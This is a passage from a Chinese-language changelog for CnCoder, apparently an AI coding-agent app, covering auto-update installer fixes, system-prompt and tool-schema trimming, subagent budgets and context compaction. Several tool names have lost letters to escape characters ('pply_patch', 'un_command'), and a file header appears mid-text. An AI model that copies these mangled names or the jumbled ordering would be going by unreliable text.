  - **系统提示词重写精炼**（6,501 → 3,259 估算 token，-50%）：核心原则由 11 条合并为 6 条，删除「Token 节约/工具规范/沟通/错误恢复」间的重复表述，子代理段与并行 hint、工具 schema 三处去重；全部硬规则（先探索后改、最小变更、构建后冒烟、高危命令、子代理默认 3/上限 4/80% 预算/100 轮等）一条不少。
  - **总结格式改为按任务自适应**：不再强制固定模板和分节——纯问答直接回答、不用总结标记；多步任务才用 `<summary-start>` 包裹一份总结，长短由任务与完成情况决定；保留"不得谎称完成、跳过必须声明、完成前逐项核对"的底线。
  - **工具 schema 瘦身**（7,928 → 4,908 估算 token，-38%）：从对外 schema 隐藏执行器仍兼容的重复别名参数（read_file 的 path/start_line/end_line，edit_file 的 path/old_string/new_string，write_file/delete_file 的 path，search_files 的 query/grep，web_search 的 pattern/search，todo_write 的 description 等）；`intent` 描述缩短并随 13 个工具线性省 token；run_command 等长描述压缩并移除对未注册工具（run_python/run_javascript/copy_file/rename_symbol/grep_search/hash_edit）的引用；各工具 guidelines 与系统提示去重。
  - few-shot 消息缩短工具调用 id 与工具结果文本（994 → 892）；自主循环提醒 215 → 79；并行派发提醒 257 → 179。
- **修复聊天记录快速滚动时内容抖动/无限重复**：Virtuoso 列表 key 此前用消息内容 hash 生成，重复的统计行/错误/同句消息发生 key 碰撞，快速滚动时同一 key 挂到多个位置。改为转换出口统一给每条展示项盖稳定下标 id（`stampStableIds`），增量追加只给新项续号、重放确定且幂等；列表补充 defaultItemHeight。
- 测试：Rust 全量无新增失败（既有失败与本次改动无关，已用 stash 对照确认）；前端 20 个测试文件 295 个用例全绿，tsc/vite 构建通过。

## [CLI/GUI 1.0.381] - 2026-09-24

### Summary of changes

- **修复自动更新"只重启、不安装"的致命问题**（用户反馈：点"立即安装并重启"后程序只是重启，重启后仍是旧版本）
  - 根因实证（用真实安装包对照实验）：
    - 引导脚本执行 `start "" /wait "setup.exe" /D="安装目录"`，**NSIS 的 `/D` 参数严禁带引号**且必须是最后一个参数（它直接取命令行末尾原文）；带引号时安装程序解析出非法路径，**静默退出码 1、什么都不装**（实测复现）。v1.0.378 CHANGELOG 中"/D 必须加引号"的结论是错的，本次纠正。
    - `start` 命令自身带有 `/D` 开关（指定启动目录），本应传给 NSIS 的 `/D=` 会被它吞掉。
    - 旧脚本无论安装成败都无条件启动旧 exe 并写"成功"标记，造成"看起来更新成功、实际还是老版本"。
  - 修复（`gui/src-tauri/src/update.rs`）：
    - 改为**全静默安装**：直接调用 `"安装包" /S /D=安装目录`（无引号、无 `start`、无向导窗口，cmd 直接等待安装退出）；实测含空格路径同样成功。
    - 安装前后对 exe 做"大小+时间戳"签名比对：**仅当退出码 0 且文件确实被替换**才启动新版并写成功标记；失败则写 `update_failed.json`（含退出码）、重启旧版，绝不误报。
    - 新增失败标记的后端命令与前端读取：启动时明确 toast"更新未安装成功（退出码 N），可重试或手动下载"。
    - 修复 `update_success_status`/`update_clear_success`/`update_failed_status`/`update_clear_failed` 四个命令**从未注册到 `generate_handler!`**（glob 导入不会自动注册）导致成功/失败提示一直弹不出的问题。
    - 安装日志改为与脚本同目录追加写；修正批处理 `exit=0>>` 被解释为 stdin 句柄重定向导致日志行丢失的问题；新增单元测试锁定脚本不变量。
- **子代理资源策略调整**：
  - 每个子代理的 token 预算改为设置中「模型上下文窗口」（general.context_window）的 **80%**（原公式为窗口−16K 后再夹在 50K~400K，且取的是模型元数据而非用户设置值）；新增 `AgentLoopConfig.context_window_override`，GUI 与 CLI（含批量 worktree 任务）均传入设置值，拿不到时回退模型元数据。例：200K→160K，500K→400K，1M→800K（取消 400K 封顶）。
  - 最大迭代次数统一 **100 轮**（code_reviewer 此前仅 15 轮/80K，一并统一）。
  - 平时**默认派出 3 个**子代理（建议值 3，硬上限仍为 4，超出分批）；系统提示词、并行 hint、工具 schema/描述同步；移除枚举中实际不支持的 `critic` 类型。
  - 内部 /review、/simplify 审查代理仍保持 10 轮/50K（固定维度窄域助手，非模型派发的并行子代理）。

## [CLI/GUI 1.0.380] - 2026-09-23

### Summary of changes

- **大幅削减每轮无效输入 token**（用户反馈：只问一句"你是谁？"，输入却达 28,713 tokens）
  - **【根因修复】few-shot 教学消息被错误持久化进会话历史**：9 条工具教学消息（name=fewshot）本应由 `step_build_prompt` 每轮重新注入，却随会话快照落盘。恢复老会话后变成「历史里一份 + 每轮新注入一份」重复发送，且教学示例引用了已删除的 `grep_search` 工具，持续误导模型。
    - `gui/src-tauri/src/lib.rs`：`clean_chat_messages()` 增加 fewshot 过滤（保存与加载双向生效，**存量脏会话下次加载时自动清理**）；agent 消息写回 `current_messages` 处增加同名过滤双重保险。
  - **系统提示词 Tier1 静态段瘦身约 45%**（10,629 → 5,226 字符）：
    - 删除整段「CodeGraph 代码图谱使用指南」（codegraph 工具早已移除，属死指令）；
    - 删除 6 个不存在工具的幻觉引用（`read_file_lines`/`grep_search`/`search_in_file`/`file_index`/`get_file_info`/`count_lines`）及围绕它们的 R36 阈值策略；
    - 核心原则、Token 节约、输出规范等章节去口语化合并，保留全部强制规则与测试依赖的关键断言字符串；
    - 子代理章节重写：删除两个大段 JSON 示例与过时预算数字（120k/100k/150k/192k、上限 7、建议 ≤3），统一为「单批最多 4 个、超出分批」（与 `MAX_CONCURRENT_AGENTS=4` 一致）；删除不存在的 `task` 工具引用；
    - 任务完成验证段保留 90% 覆盖率核对规则，删除冗长的 22 项 bug 示例。
  - **工具 schema 瘦身约 17%**（11,556 → 9,580 字符）：`intent` 字段的英文长描述（230 字符 × 13 工具）压缩为一句中文，字段机制与必填性不变；修正 `run_subagents_parallel` 描述/参数/snippet 中"并发上限 2"为 4；并行提醒 hint 中"3-7 个区域"同步修正。
  - **桌面打包规则改为按需注入**：Electron 构建验证 5 条铁则（约 900 字符）此前每轮无条件注入，普通问答（如"你是谁"）纯白花销；现仅在最近消息命中 electron/tauri/nsis/打包/exe 等关键词时注入，规则本身一条不少。
  - **环境信息块压缩约 60%**（约 900 → 350 字符）：合并重复的 Shell 约定长段，移除 `copy_file`/`rename_symbol` 两个不存在工具的引用。
  - few-shot 并行搜索示例由已删除的 `grep_search` 改为 `search_files`（content/pattern 双模式参数）。
  - 实测首轮固定开销由 ~9,660 估算 token 降至 ~6,560（**-32%**），且功能行为不变；普通对话每轮再省约 1,250 字符动态注入。
- **修复预存测试编译错误**：`crates/cncoder-tools/tests/bugfix_test.rs` 仍调用随内置 MCP 模块一并删除的 `github_api_error_for_test`（v1.0.378 起 `cargo test --workspace` 无法编译），移除该死测试函数。

## [CLI/GUI 1.0.379] - 2026-09-23

### Summary of fixes

- **修复聊天记录滚动时内容重复/重叠**（用户反馈：鼠标滚轮查看历史消息时，部分内容重复出现遮挡真正该显示的内容）
  - 根因：`getItemId` 对 `task_summary` 类型用 `summary-${index}` 作为 Virtuoso `computeItemKey`。向上滚动加载历史消息时新条目整体前置，已有条目的绝对索引前移 → key 漂移 → Virtuoso 无法将旧 DOM 节点匹配到新条目 → 节点复用错乱。且去重逻辑是 per-batch/per-turn 而非全局，列表中可存在多个内容完全相同的 `task_summary`，内容 hash 无法区分。
  - 修复 1：`ChatDisplayItem` 的 `task_summary` 变体增加可选 `id?: number`；模块级计数器 `taskSummaryIdCounter` + 导出 `getTaskSummaryId()`，在 3 个创建点分配稳定唯一 id；`getItemId` 改为 `summary-${item.id ?? index}`，key 与位置解耦。
  - 修复 2：`ChatPanel.tsx` 的 `MessageItem` memo 比较器补充 `prevProps.index === nextProps.index`，防止索引前移后 `isFirstAfterUser` 等派生 prop 陈旧化。
  - 参考：commit 1ddb427 用同类模式修复了 `process_collapse` 的滚动重复问题。

## [CLI/GUI 1.0.378] - 2026-09-23

### Summary of changes

- **自动更新引导脚本加固 v2**（v1.0.377 → v1.0.378）
  - 新增：旧进程死透后等文件句柄释放的轮询（最多 30 次 × 1s = 30 秒）——NSIS 刚启动就遇到文件被锁会报错退出，这是最后一道防线
  - 新增：NSIS 退出后额外等 3 秒让它 release 清理中的文件
  - 新增：所有阶段写更细粒度的日志（\[1\]\[2\]\[4\]\[5] 编号），下次再失败一眼看出卡在哪步
  - 修正注释：/D= 必须用引号包围（CommandLineToArgvW 会自动剥离引号得到干净路径），v1.0.377 注释误导说不能加引号——实测验证引号才是对的
  - v1.0.377 已发布但尚未验证——本次是保守性加固，同时修正了 v1.0.377 里写反的注释

## [CLI/GUI 1.0.377] - 2026-09-23

### Summary of changes

- **自动更新重启/安装不生效彻底修复**（v1.0.376 发布后用户反馈：APP 关掉了但没重启，手动重启后还是老版本）
  - 现场勘验：v1.0.376 setup.exe 下载成功、引导脚本生成成功、NSIS 覆盖旧 exe 成功  
    （ProductVersion 已 = 1.0.376），但脚本最后几行（写成功标记 + 启动新版）根本没执行  
    —— update_success.json / update_pending.json 都不存在
  - 根因 1：引导脚本的 start "" /wait setup.exe 没带 /D=，NSIS 默认装到  
    %LOCALAPPDATA%\Programs\CnCoder\，而用户实际运行的是 D:\ProgramFiles\CnCoder  
    （便携版目录），导致"旧版看起来没变"——其实新版装到了别处
  - 根因 2：脚本写成功标记 + 启动新版没加重试——NSIS 向导刚关闭时可能还在清理，  
    exe 短暂不可访问，if exist 就这么误判"安装失败"跳过后续
  - 修复 1：NSIS 加 /D=install_dir 锁目录——便携版和 NSIS 版都能正确覆盖原位置
  - 修复 2：启动新版加重试（最多 10 次 × 1s），同时用 enabledelayedexpansion
  - 修复 3：全程写 install_update_bootstrap.log 到 temp_dir，下次再失败看日志就知道卡在哪

## [CLI/GUI 1.0.376] - 2026-09-23

### Summary of changes

- **根因修复**：任务完成/需要用户提问时没有系统通知 + 声音提醒（用户多次反馈）
  - 根因：	auri-plugin-notification 的 plugin:notification|notify 在 Windows 上静默失败  
    （后端调了 toast 但 Windows 不弹气泡，AUMID 虽然设了 com.cncoder.app 但插件内部可能  
    对模板或图标有额外要求）。play_system_sound 仅用 powershell 5.1 播声音是 OK 的，  
    但前端之前是两层调用——先调 playSound 再调 notify——两层都可能各自静默失败
  - 修复：完全绕过 tauri-plugin-notification，新增后端统一命令 show_system_notification，  
    通过 PowerShell 内联脚本直接调 WinRT ToastNotificationManager.CreateToastNotifier  
    ('com.cncoder.app').Show(toast) + System.Media.SystemSounds 播提示音，一个命令搞定两件事。  
    前端 notification.ts 改为统一调这个命令。macOS/Linux 也做了跨平台 fallback
  - 实测：PowerShell WinRT toast + System.Media 声音均工作正常，注册表里 com.cncoder.app  
    已被 Windows 正确识别
  - 影响：任务完成（done 事件）、审批/提问（approval_required/permission_required 事件）  
    两种场景的系统通知 + 声音现在都能可靠触发# Changelog

本文件记录 CnCoder 的版本变更历史。

格式基于 [Keep a Changelog](https://keepachangelog.com/zh-CN/1.1.0/)，版本号遵循 [Semantic Versioning](https://semver.org/lang/zh-CN/)。

## [CLI/GUI 1.0.374] - 2026-09-23

### Summary of changes

- **修复**：设置→外观→思考折叠预览字符数不再生效的问题（补充 `useEffect` 依赖，确保配置变更后立即重算折叠状态）
- **修复**：流式输出期间用户滚离底部后 10 秒无操作自动恢复跟随，避免内容重复卡死需重启

## [CLI/GUI 1.0.373] - 2026-09-23

### Summary of changes

并行子代理结果父代理可见性提升：单任务截断上限从 12000 → **16000 字符**。  
7 任务 × 16000 ≈ 112K，父代理 200K context 仍有 44% 余量。

## [CLI/GUI 1.0.372] - 2026-09-23

### Summary of changes

**🐞 工具调用根因修复：废弃工具名→别名重写 + 并行子代理结果不截断**

- 🔄 **sanitize_tool_name 第 5 步：废弃工具名→现有工具重写**（实测 session：grep_search 被调 4 次全 ToolNotFound）
  - grep_search / search_content / grep → search_files
  - git_diff / git_status / git\_* →  
    un_command
  - copy_file →  
    un_command
  - search_session_history →  
    ead_session_history
- 🛠️ **collect_partial_findings 扩展为同时收集 tool_call 结果摘要**
  - 探索型子代理 80%+ 的发现藏在 run_command/search_files/read_file 等工具结果里
  - 此前只收 assistant 正文，触顶时 tool_result 全丢 → 父代理只能拿到"最后一分钟草草写的总结"
  - 现在额外抓最近 15 条工具结果的 1500 字符摘要，带"🛠️ 工具结果摘要"区块合并进阶段性结论
- ✂️ **并行子代理结果合并策略改进**
  - 截断从"硬砍末尾 6000"改为"中间砍 12000"（保留头尾 2/3+1/3，丢弃中间冗长过程）
  - 父代理 200K context 完全承受（7 任务 × 12000 ≈ 84K）
- 📊 **token 预算链已查清**：agnes-3.0-flash 200K context → 动态计算 budget = clamp(200K-8K-8K, 50K, 400K) = 184K

## [CLI/GUI 1.0.371] - 2026-09-23

### Summary of changes

**🏗️ 跨窗口打开历史项目完整实现 + 动态窗口标题**

- 🆕 **跨进程窗口注册表**（~/.cncoder/windows_registry.json）：每个存活窗口注册 {pid, project_root, hwnd}；setup 注册、CloseRequested 反注册、启动时自动清理陈旧条目
- 🔄 **launch_new_window 三分支决策**：
  - **SAME_PROCESS**：本窗口已打开 → toast "本项目已经在当前窗口中打开"，**不 reload 不开新窗口**
  - **FOCUSED**：其他窗口已打开 → Windows SetForegroundWindow + BringWindowToTop 拉到前台
  - **LAUNCHED**：无窗口打开 → spawn 新进程 --project-root PATH
- 📝 **动态窗口标题**：setup 时若 project_root 为空 → "请打开项目或文件夹-CnCoder"；set_config("project_root") 后自动更新为 文件夹名-CnCoder
- 🐛 **fix setup→emit race**：setup 中命令行 --project-root 改为 AppState 兜底 + 1.5s/2.5s 双 emit；新增 get_pending_project_root command 让前端主动 query

## [CLI/GUI 1.0.370] - 2026-09-23

### Summary of changes

**🛠️ "从历史项目中打开"全流程修复**：此前点击历史项目要么在当前窗口盲切（丢会话），要么第二窗口里根本加载不起来。v1.0.370 重构为多进程隔离架构：

- 🆕 **后端 launch_new_window command**：canonicalize 比对当前窗口项目根 → 相同返回 ALREADY_OPEN 让前端提示；不同则 spawn 新进程 --project-root PATH（Windows 用 CREATE_NEW_PROCESS_GROUP + DETACHED_PROCESS 完全独立）
- 🆕 **命令行参数 --project-root**：新进程启动后 setup 钩子 emit "app-start-open-project" event，前端自动调 set_config("project_root") → 复用后端完整的 reload_plugin_runtime + 清空会话 + sandbox 重建逻辑
- 🔁 **set_config 完整复用 0 代码重复**：后端 project_root 变更的所有副作用（重置会话状态、PluginRuntime 重建、sandbox 授予权限、recent_projects 去重更新）全部通过 set_config 入口自然触发

### 用户体验

| 场景          | 行为                       |
| ----------- | ------------------------ |
| 点当前窗口正在用的项目 | ⚠️ toast "当前项目已经在本窗口中打开" |
| 点其他历史项目     | ✅ 新窗口进程启动，自动加载目标项目       |

## [CLI/GUI 1.0.369] - 2026-09-23

### Summary of changes

**Breaking: 精简内置工具集到 13 个**（此前 registry 注册 20 个，其中 7 个已废弃/别名/冷门，全部彻底删除）：

- 🔧 **彻底删除 7 个废弃工具**：pply_patch、git_diff、git_status、copy_file、search_content、grep_search、search_session_history
  - 删独立模块文件 patch.rs（1223 行）、hashline.rs（1320 行）
  - 删所有 registry register 块、dispatch arm、partition/types/agent 里的字符串引用
  - 别名映射 search_content → search_files、git_status → run_command
  - 净减 **2766 行**
- ✨ **丰富  
  ead_session_history**：补齐 registry 参数 schema（scope/role_filter/from_offset/count/fallback），支持只读用户指令、只读助手总结、不用指定 session_id 自动 fallback
- 🐛 **新增 sanitize_tool_name() 防止 ToolNotFound**：LLM 输出的 tool_call.name 常混入 HTML 标签残片（如 "git add -A\n</parameter"），execute() 入口统一清洗；6 个单元测试覆盖实测场景
- 🧠 **系统提示词强化"先查清根因再动手"**：bug 修复强制先定位 root cause 再改代码；第一步通常是"定位根因"
- 🧩 **修复第二窗口崩溃**：working_dir 用 %TEMP%\cncoder_second_instance 隔离；process lock retry + flush；directory walker MAX_WALK_DEPTH=128 + symlink 保护

### Remaining 13 builtin tools

read_file · write_file · edit_file · delete_file · move_file · list_directory · search_files · run_command · web_search · todo_write · run_subagents_parallel · list_sessions · read_session_history

## [CLI/GUI 1.0.359] - 2026-09-22

### Pi 对齐 #11 P1-2：Plan-Boundary Compaction

**核心思想（参考 SoL-Pi `online-context-compact/extension.ts` + `economics.ts` + `plan.ts`）**：

默认只在 `todo_write` 标记 step 完成（boundary）时才触发 compaction。避免"任务半途中压缩导致挂起操作丢失"。

**实现机制**：

1. AgentLoopState 新增 5 个 boundary tracking 字段：`current_boundary_turns`（当前 boundary 内的 turn 数）、`completed_boundary_request_counts`（历史每个 boundary 的 turn 数，Pi 叫 `completedBoundaryRequestCounts`）、`pending_boundary`（等待消费的 boundary 信号）、`last_todos_json`（上一轮 todos statuses snapshot，用于检测 completed 增量）、`plan_boundary_compaction_count`（已执行次数，区分 first vs subsequent）
2. `sync_task_steps_from_todo_write` 末尾增加 boundary detection：对比本轮 vs 上轮 `completed` 状态数，有增量则设置 `pending_boundary = Some(delta)`，并把当前 boundary 的 turn 数 push 进历史
3. `step_build_prompt` 里 `needs_compaction_for_messages` 检查重写为 plan-boundary gate：
   - **有 pending_boundary** → 正常触发（最佳 boundary）
   - **无 pending_boundary 但接近硬上限**（≥ threshold - 16384 token）→ 强制触发（window_protection，与 Pi `DEFAULT_COMPACTION_ECONOMICS.windowReserveTokens` 对齐）
   - **无 pending_boundary 且 context 还够** → 抑制，等下一个 step 完成
4. 空转（compaction_no_reduction）时也消费 pending_boundary，让下一轮重新积累

**与 Pi 原版的取舍**：

- ✅ 保留：plan boundary 作为 compaction 唯一合法触发时机、window_protection 硬阈值、boundary request count 历史记录
- ❌ 简化：去掉 Pi 那套完整 `decideCompaction` economics（breakeven requests / cache debt / firstCompaction scale / subsequent margin）——那套需要 provider 的 cacheWriteReadRatio 和更复杂的状态持久化，当前 cncoder 架构不支持
- ❌ 简化：去掉 Pi 的 `agent_settled` hook + abort turn + post-compact reminder 自动注入——cncoder 的 compaction 是同步阻塞的（`handle_event(AgentEvent::CompactionNeeded).await`），不需要 abort + 重进

```
agent.rs (AgentLoopState struct + Default + sync_task_steps_from_todo_write boundary detection + step_build_prompt compaction gate)
```

## [CLI/GUI 1.0.358] - 2026-09-22

### Pi 对齐 #11：Then-Run 原子化 + 工具精简 + 简化 Reducer + 指南补齐

**P0 Then-Run（Action Fusion）**：edit_file / write_file / apply_patch 三个文件修改工具现在支持可选 `then_run` 参数——传一个命令进去，工具成功后立即执行，两个 observation 合并成一个。build/test 工作流平均节省 40-50% 的模型 round-trip。Schema 已自动暴露给模型（系统提示词 Tier1 已加 then_run 用法）。

**P0 工具渐进式废弃**：4 个工具（search_content / git_status / git_diff / copy_file）标记为废弃。executor 里保留 dispatch 保证外部 MCP 兼容，但新代码/新会话模型不会再推荐。替代方案：search_files 的 content 参数、run_command("git status")、run_command("git diff")、run_command("cp")。

**P1 简化版 Reducer**：bash 工具 stdout 截断新增本地诊断行提取——只保留 error/warning/fail/panic/exception 关键词及其上下文各 2 行。如果大部分行都重要（≥50%）直接返回原文。stderr 保持原样 10KB 限制。

**P1 Observation Pack**：所有输出截断位置（smart truncate / error-priority truncate / head-tail truncate）自动加 `, full output available via read_tool_result` 标记，让模型知道被截断内容的完整获取方式。

**P2 Tier1 指南补齐**：delete_file + run_subagents_parallel 两个工具补上了 system_prompt_snippet + usage_guidelines。至此 Tier1 有指南的工具数从 22 → 24。

**未做（Plan-Boundary Compaction）**：留到下一版本，改动面大（agent 主循环 + todo_write hook），需要实际使用验证边界触发时机。

```
registry.rs
executor.rs（run_then_run / execute_run_command 后处理 / extract_diagnostic_lines / truncate 标记）
```

## [CLI/GUI 1.0.357] - 2026-09-22

### Pi 对齐 #10：工具使用指南注入系统提示词

实现 Pi 式 `promptSnippet` + `promptGuidelines` 机制——让每个工具贡献一句话 + 2-3 条精简规则到系统提示词 Tier1。

| 改动               | 文件          | 说明                                                                                                                                       |
| ---------------- | ----------- | ---------------------------------------------------------------------------------------------------------------------------------------- |
| Tool 结构体加新字段     | types.rs    | `system_prompt_snippet: Option<String>` + `usage_guidelines: Vec<String>` + `with_*` builder                                             |
| ToolRegistry 新方法 | registry.rs | `system_prompt_section()` 汇总所有工具贡献为 XML 标签化字符串                                                                                           |
| 6 个关键工具填指南       | registry.rs | read_file / write_file / edit_file / apply_patch / search_files / run_command / list_directory                                           |
| Tier1 注入         | context.rs  | `PromptBuilder` 加 `tools_prompt_section` + `set_tools_prompt_section()` + `build_system_message_split()` 拼入 + `compute_static_hash()` 哈希 |
| AgentLoop 初始化    | agent.rs    | `AgentLoop::new()` 自动从 `executor.registry()` 取并注入                                                                                        |

**为什么有价值**：把"edit 的 old_str 必须精确匹配"这类关键规则从 JSON schema 的 description 里抽到 Tier1 静态前缀里，模型更容易注意到。会话期间不变，不影响 cache 命中率。

**向后兼容**：所有 Tool 的新字段默认 `None`/空 Vec，不填指南的工具不注入，对 MCP 工具无影响。

**验证**：✅ `cargo check --workspace` 通过，仅 7 条预存 warning

---

## [CLI/GUI 1.0.356] - 2026-09-22

### Pi 深度对齐：5 项工具/截断/compact 健壮性改进

对比 Pi 的 12 条差异，本轮按 ROI 实现了 5 项（#3/#9/#11/#12，#5 已存在无需改，#6 已实现）。

| Pi 改进点                                                                         | cncoder 改动                                                                                       | 影响文件        |
| ------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------ | ----------- |
| 工具输出双维度截断（`truncate.ts`: 2000 行 + 50KB）                                        | 新增 `truncate_output_smart_v2()` + `TruncationResult` 元数据，bash stdout 改用双维度                       | executor.rs |
| Edit 参数 3 层 prepare（`edit.ts`: JSON string→array / single→array / legacy→迁移）   | 新增 `prepare_edits_arg()` + `normalize_edits_value()`，修复 Opus 4.6/GLM-5.1 等模型的 edits 字段序列化错误      | executor.rs |
| Grep 单行 500 字符截断（`truncate.ts`: `GREP_MAX_LINE_LENGTH=500`）                    | 新增 `truncate_grep_line()`，ripgrep 路径 + fallback 路径均应用                                            | executor.rs |
| auto_compact 绝对 reserve（`compaction.ts`: `contextWindow - reserveTokens=2000`） | `should_auto_compact` 追加 `budget.used >= total_capacity.saturating_sub(2000)` 兜底检查，小窗口下避免压缩后立即溢出 | context.rs  |

**未改**：

- #5 文件追踪 XML 结构化：cncoder compaction 已用 `<read-files>` / `<modified-files>` 标签化注入，无需追加
- #6 compaction 中 tool_result 2000 字符截断：cncoder 已有 `TOOL_RESULT_MAX_CHARS=2000`
- #10 promptSnippet/promptGuidelines：待规划（需要 Tool 结构体增字段 + build_system_message 拼入）

**向后兼容**：旧函数 `truncate_output_smart()` 保留，别名参数（old_str/old_string/file_path/path 等）全部保留。

**验证**：✅ `cargo check --workspace` 通过，仅 7 条预存 warning 无新增

---

## [CLI/GUI 1.0.354] - 2026-09-21

### Pi 式迭代式结构化 LLM compaction：从 DISABLED 到严格对齐 earendil-works/pi

**核心改动**：把 `compact_with_llm` 从 DISABLED stub（直接返回 Ok(false)）重新实现为 Pi 式迭代式结构化摘要。此前被禁用的原因是"太贵 + compaction makes model dumber"——Pi 用三个设计解决了这两个问题。

**严格参照 Pi 的实现**（`packages/coding-agent/src/core/compaction/compaction.ts` 的 SUMMARIZATION_PROMPT / UPDATE_SUMMARIZATION_INSTRUCTIONS / completeSummarization / generateSummary）：

| Pi 设计                                                                                                | cncoder 对应                                                                                                                                   | 解决的问题                                                        |
| ---------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------ |
| 固定格式 Goal/Constraints/Progress(Done/InProgress/Blocked)/Key Decisions/Next Steps/Critical Context    | `build_compaction_prompt()` 的 initial_prompt 字符串                                                                                             | 避免 LLM 自由发挥导致摘要结构混乱、后续续行模型"看不懂"                              |
| 迭代式更新（UPDATE_SUMMARIZATION_INSTRUCTIONS）：有 previous summary 时 PRESERVE 旧内容 + ADD 新 + UPDATE Progress | `previous_summary` 存在时走 update_prompt 分支                                                                                                     | 避免每次从零生成丢失历史；增量更新 token 更省                                   |
| 独立 LLM 请求：`system=summarizer` + `user=<conversation>...</conversation> + 指令`（不是原样重放对话历史）             | `compact_with_llm` 构建的 2 条 ChatMessage 形态                                                                                                    | LLM 不会把对话历史当作待继续的会话来回复"哦让我接着做"，而是严格按 instructions 输出 summary |
| `cacheRetention: "none"`（compaction 不污染 prompt cache）                                                | 当前 cncoder provider 层尚未暴露 cacheRetention 选项，但通过**完全独立的 prompt 结构**（summarizer system + `<conversation>` user）确保与主请求的 Tier1/2/3 三层 prompt 不重合 | 避免一次性 compaction 请求挤占主请求的 prompt cache 空间                    |
| 安全检查：`finish_reason != "length"`（拒绝不完整摘要）                                                            | 代码中显式检查 `choice.finish_reason == "length"` 则 warn + 返回 Ok(false)                                                                             | 防止 token cap 时截断的残缺摘要被保存                                     |
| 安全检查：LLM 不应 tool_call（summary 任务是纯文本生成）                                                              | `ChatRequest { tools: None, ... }`                                                                                                           | 防止 LLM 在摘要任务中尝试 tool_call                                    |
| `temperature: 0.0`（摘要要稳定可复现）                                                                         | `temperature: Some(0.0)`                                                                                                                     | 同样的对话历史多次摘要应该输出一致，便于缓存对比                                     |
| token 预算：`min(0.8 * reserveTokens, model.maxTokens)`                                                 | `min(0.8 * 20% * capacity, provider.max_output_tokens())`                                                                                    | 经济性，摘要预算合理                                                   |
| `serializeConversation`（把消息序列化成 role+content 纯文本，LLM 不会当作待继续会话）                                      | `serialize_conversation_to_text()`：`[USER]... [ASSISTANT]... TOOL_CALL: name args=... [TOOL_RESULT] (tool=...)`                              | compaction 任务是"总结"不是"继续对话"，纯文本序列化避免 LLM 混淆                   |

**改动文件**：`crates/cncoder-core/src/context.rs`（+3 个新函数 + `compact_with_llm` 完整实现 + 测试更新）

**测试**：

- ✅ `cargo check --workspace` 通过
- ✅ 78 compaction 相关测试全过（更新了 2 个旧测试从"缓存对齐形态"改为"Pi 式独立请求形态"）
- ✅ 完整套件 1918 passed / 1 预存在失败（通道 SendError，与 compaction 无关）

**为什么这次能解决 "compaction makes model dumber"**：

1. **固定格式**让后续续行模型有稳定的认知骨架（Goal → Progress → Key Decisions → Next Steps）
2. **迭代式**让增量摘要不会丢失历史（"preserve all previous, add new" 比"从零生成"更安全）
3. **独立请求**让 LLM 明确知道这是"总结任务"不是"继续对话"，不会跑偏

## [CLI/GUI 1.0.353] - 2026-09-21

### Pi 级对比分析：确认 cncoder 架构已对齐 Pi，记录差距给后续迭代

**核心结论**：经过对 `E:\develop\cncoder-ref\pi`（earendil-works/pi）三大核心机制的深度对比，**cncoder 已经在架构层面做了 Pi 级的大部分准备工作**。本轮没有新增代码改动，而是完成了系统性的差距分析。

---

### 对比发现：已对齐的能力

| 维度                      | Pi 做法                                               | cncoder 实现                                                                    | 结论              |
| ----------------------- | --------------------------------------------------- | ----------------------------------------------------------------------------- | --------------- |
| **timestamp 稳定化**       | Message 有 timestamp，但 API 层显式挑选字段剥离                 | ChatMessage 所有构造器默认 timestamp_secs=None；Serialize skip_serializing_if=is_none | ✅ 已对齐（v1.0.351） |
| **系统提示词日期**             | 会话固定时间，非每次推理 Utc::now()                             | session_created_at.format("%Y-%m-%d")，注入 semi_parts                           | ✅ 已对齐           |
| **System Prompt 分层**    | XML tag sections（preamble/tools/rules/cwd...），独立可替换 | Tier1 静态前缀（compute_static_hash 检测）+ Tier2 半动态中段 + Tier3 动态后缀，三条独立 system 消息   | ✅ 架构等效          |
| **增量构建**                | buildSystemPromptSections + diff sections           | build_system_message_incremental + last_system_build 缓存                       | ✅ 等效            |
| **Tier1 变化检测**          | （Pi 隐式通过 sections diff）                             | compute_static_hash() 哈希检测，不变跳过重建                                             | ✅ 更显式           |
| **本地缓存**                | 无（纯 provider 端）                                     | PromptCache::with_default_dir(100)                                            | ✅ cncoder 额外多一层 |
| **keepRecentTokens 策略** | 默认 20k token 倒序累积确定 cut point                       | TokenBudget RECENT_TAIL_BUDGET_RATIO 预算制 verbatim tail                        | ✅ 等效            |

---

### 对比发现：存在差距（留给后续迭代）

| 维度                               | Pi 实现                                                                                                       | cncoder 现状                                                                                       | 差距规模 | 落地难度                               |
| -------------------------------- | ----------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------ | ---- | ---------------------------------- |
| **Compaction LLM 结构化摘要**         | ✅ 固定格式（Goal/Progress/Key Decisions）+ 迭代式更新（UPDATE_SUMMARIZATION_INSTRUCTIONS）+ `cacheRetention: "none"` 一次性 | **DISABLED**！compact_with_llm 直接返回 Ok(false)，只有规则式微压缩 + assemble_prepared_digest_summary 预生成摘要拼装 | 大    | 极高（重新实现 LLM compaction 引擎）         |
| **Cache Warmer 主动刷新**            | ✅ prompt cache TTL 90% 时发 maxTokens:1 刷新；经济性决策 continuationProbability * missCost - warmCost ≥ $0.05        | 完全没有                                                                                             | 大    | 高（需要 provider API 支持 + 定时器 + 成本模型） |
| **Compaction 请求 cacheRetention** | compaction 请求显式设 `cacheRetention: "none"`（一次性，不污染 prompt cache）                                             | 未区分，所有请求同样处理                                                                                     | 中    | 中低（provider 层加选项透传）                |
| **CompactionEntry 文件跟踪**         | details.readFiles + details.modifiedFiles 累积追踪                                                              | cncoder-core 有 auto_compact_threshold 但 compaction 记录格式不同                                        | 小    | 低                                  |

---

### Pi Compaction 核心机制详解（摘自 compaction.md + compaction.ts）

**为什么 Pi 不会有 "compaction makes model dumber" 问题**：

1. **迭代式更新而非从零生成**：
   ```
   // Pi 的 UPDATE_SUMMARIZATION_INSTRUCTIONS 提示词
   // "Update the existing structured summary with new information. RULES:
   //  - PRESERVE all previous Goals/Progress/Key Decisions
   //  - UPDATE the Progress section: move items from In Progress to Done
   //  - ADD only new decisions, never overwrite old ones"
   ```
2. **固定结构化格式**：
   ```markdown
   ## Goal
   ## Progress
   ### Done
   ### In Progress
   ## Key Decisions
   - **[Decision]**: [Brief rationale] (preserve all previous, add new)
   ```
3. **summary 请求标记为一次性**：`cacheRetention: "none"`，不污染 provider prompt cache

